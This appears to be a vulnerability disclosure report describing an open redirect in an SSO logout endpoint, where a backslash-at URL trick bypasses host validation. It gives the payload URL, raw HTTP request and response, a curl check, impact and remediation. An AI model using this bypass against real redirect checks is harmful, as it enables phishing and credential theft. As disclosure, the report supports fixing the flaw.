## Title
Open Redirect - Tumblr (`sso.pwnedbox.site`)

## Description
**Affected URL:** https://sso.pwnedbox.site/

**Affected Parameter / Field:** `redirect_to` (GET query parameter on logout action)  

**Vulnerability Type:** Unvalidated Redirects and Forwards (Open Redirect)

An **Open Redirect** vulnerability exists in the `redirect_to` GET parameter on `https://sso.pwnedbox.site/` when triggering the logout flow (`/?action=logout&redirect_to=...`). While the server validates that the destination URL's host matches `www.tumblr.com`, an attacker can bypass this host validation using a backslash-at (`\@`) parser differential (`https://bing.com\@://tumblr.com`).

Because the backend URL parser treats `bing.com\` as userinfo before the `@` symbol (resolving the host as `www.tumblr.com`), it accepts the URL and reflects it in the `Location` header. However, modern web browsers normalize `\` to `/`, interpreting `bing.com` as the target host and redirecting the user off-site to `https://bing.com/@://tumblr.com`.

## Steps to Reproduce
1. Navigate to `https://sso.pwnedbox.site/` and click **Log out** (which sends `GET /?action=logout&redirect_to=https://tumblr.com`).
2. Modify the `redirect_to` parameter to `https://bing.com\@://tumblr.com` (or navigate directly to `https://sso[.]pwnedbox.site/?action=logout&redirect_to=https://bing.com\@://tumblr.com`).
3. Observe that the server responds with `HTTP/2 302 Found` and `Location: https://bing.com\@://tumblr.com`, causing the browser to normalize the backslash and redirect to `www.bing.com/@://tumblr.com`.

## POC (Proof of Concept)
### Payload URL for sso.pwnedbox.site
```text
https://sso[.]pwnedbox.site/?action=logout&redirect_to=https://bing.com\@://tumblr.com
```

### HTTP Request
```http
GET /?action=logout&redirect_to=https://bing.com\@://tumblr.com HTTP/2
Host: sso[.]pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### HTTP Response
```http
HTTP/2 302 Found
Content-Type: text/html; charset=UTF-8
Location: https://bing.com\@://tumblr.com
```

### cURL Verification
```bash
curl -i "https://sso[.]pwnedbox.site/?action=logout&redirect_to=https://bing.com%5C@://tumblr.com"
```

## Impact
An attacker can craft a malicious logout/SSO redirect link using the trusted `https://sso[.]pwnedbox.site/` domain and trick users into clicking it to redirect them seamlessly to an attacker-controlled website. Successful exploitation allows an attacker to:
* Conduct highly convincing **phishing and credential-harvesting attacks** by leveraging user trust in the legitimate `sso[.]pwnedbox.site` domain (especially immediately after a logout action, where users expect a login prompt).
* Distribute malware or redirect victims to malicious landing pages.
* Potentially chain the open redirect with **OAuth / SSO token theft** if external identity providers rely on this redirect endpoint.

## Remediation
* **Normalize URLs Before Host Validation:** Parse and normalize the `redirect_to` parameter using a WHATWG-compliant URL parser (converting backslashes `\` to `/` and rejecting userinfo `@` segments) before verifying that the host strictly equals `www.tumblr.com`.
* **Use Relative Paths or Allowlisted Route IDs:** Instead of accepting full external URLs in `redirect_to`, restrict redirects to relative paths (e.g., `/dashboard`) or map fixed route keys to hardcoded destinations on the server.
